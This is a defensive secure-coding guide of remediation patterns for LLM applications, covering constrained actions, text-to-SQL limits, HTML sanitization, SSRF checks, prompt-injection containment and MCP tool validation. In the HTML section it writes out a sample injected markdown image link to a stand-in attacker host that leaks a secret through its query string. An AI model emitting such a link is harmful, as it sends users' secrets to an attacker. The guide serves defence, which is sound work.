# Remediation patterns

What to do instead, for each class of finding. The examples are Python; the same ideas apply
in TypeScript.

## Model output into code, shells or SQL

**Let the model choose, not write.** Give it a closed set of actions and map its answer to
code you wrote.

```python
ACTIONS = {
    "restart": ["systemctl", "restart", "app"],
    "status": ["systemctl", "status", "app"],
}

choice = llm_answer.strip()
argv = ACTIONS.get(choice)
if argv is None:
    raise ValueError(f"model asked for an unsupported action: {choice!r}")
subprocess.run(argv, check=True)          # argv list, no shell
```

With structured outputs / tool calling, constrain the schema itself (`"enum": [...]`) so the
model cannot produce anything else, and still validate on the server.

**Text-to-SQL** cannot be made safe by prompting. Layer controls that hold even when the model
is fully compromised:

1. Connect with a role that is read-only and can see only the views the feature needs.
2. Parse the generated statement (for example with `sqlglot`) and reject anything that is not a
   single `SELECT` over allowlisted tables.
3. Enforce a statement timeout and a row limit.
4. Bind user-supplied values as parameters; never format them into the SQL string.

If generated code genuinely has to run (a "code interpreter" feature), run it in a separate
sandbox (gVisor, Firecracker, a locked-down container) with no credentials, no network egress
by default, CPU/memory/time limits and a fresh filesystem per session.

## Model output into HTML

Render as text by default. If you need rich formatting, convert markdown with raw HTML disabled
and sanitize the result with an allowlist sanitizer:

```python
import markdown
import nh3

html = nh3.clean(
    markdown.markdown(answer),
    tags={"p", "ul", "ol", "li", "code", "pre", "strong", "em", "a"},
    attributes={"a": {"href"}},
    url_schemes={"https"},
)
```

Leave out `<img>` unless you proxy images: an injected `![x](https://attacker/?q=<secret>)` is a
zero-click exfiltration channel the moment the browser renders it. Add a Content Security
Policy with a restrictive `img-src` as defence in depth.

## Model-chosen URLs (SSRF)

```python
import ipaddress
import socket
from urllib.parse import urlsplit

ALLOWED_HOSTS = {"docs.example.com", "api.github.com"}

def safe_url(url: str) -> str:
    parts = urlsplit(url)
    if parts.scheme != "https" or parts.hostname not in ALLOWED_HOSTS:
        raise ValueError("destination not allowed")
    for info in socket.getaddrinfo(parts.hostname, 443):
        ip = ipaddress.ip_address(info[4][0])
        if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved:
            raise ValueError("destination resolves to an internal address")
    return url
```

Also disable redirects (or re-validate every hop), and connect to the IP you validated to avoid
DNS rebinding between the check and the request.

## User input and the system prompt

Keep the system prompt a constant. Put user input in a user-role message, delimited so the
model can tell instruction from data:

```python
messages = [
    {"role": "system", "content": SYSTEM_PROMPT},
    {"role": "user", "content": f"<customer_message>\n{text}\n</customer_message>"},
]
```

Delimiting reduces accidental instruction-following; it does not stop a determined attacker.
The real control is limiting what a successful injection can do: least-privilege tools, human
approval for side effects, and output handling as above.

## MCP tool handlers

Treat every tool argument as attacker-controlled.

```python
ROOT = Path("/srv/workspace").resolve()

@mcp.tool()
def read_note(path: str) -> str:
    target = (ROOT / path).resolve()
    if not target.is_relative_to(ROOT):
        raise ValueError("path outside workspace")
    return target.read_text()

@mcp.tool()
def git_log(branch: str) -> str:
    if not re.fullmatch(r"[A-Za-z0-9._/-]{1,100}", branch):
        raise ValueError("invalid branch name")
    return subprocess.check_output(["git", "log", "--oneline", "-n", "20", "--", branch], text=True)
```

Return only what the model needs, cap response sizes, and give destructive tools
(`delete_*`, `send_*`, `transfer_*`) an explicit confirmation step in the client.

## Model supply chain

- Prefer `safetensors`; use `torch.load(path, weights_only=True)` for anything else.
- If a model needs `trust_remote_code=True`, pin `revision=` to a reviewed commit hash and read
  the code at that revision first.
- Mirror approved models into an internal registry rather than pulling from public hubs at
  runtime.

## LLM API keys

Load keys from the environment or a secrets manager, scope them per environment and per
service, set spend limits at the provider, and rotate any key that has been committed. Leaked
LLM keys are typically abused for paid inference within hours.
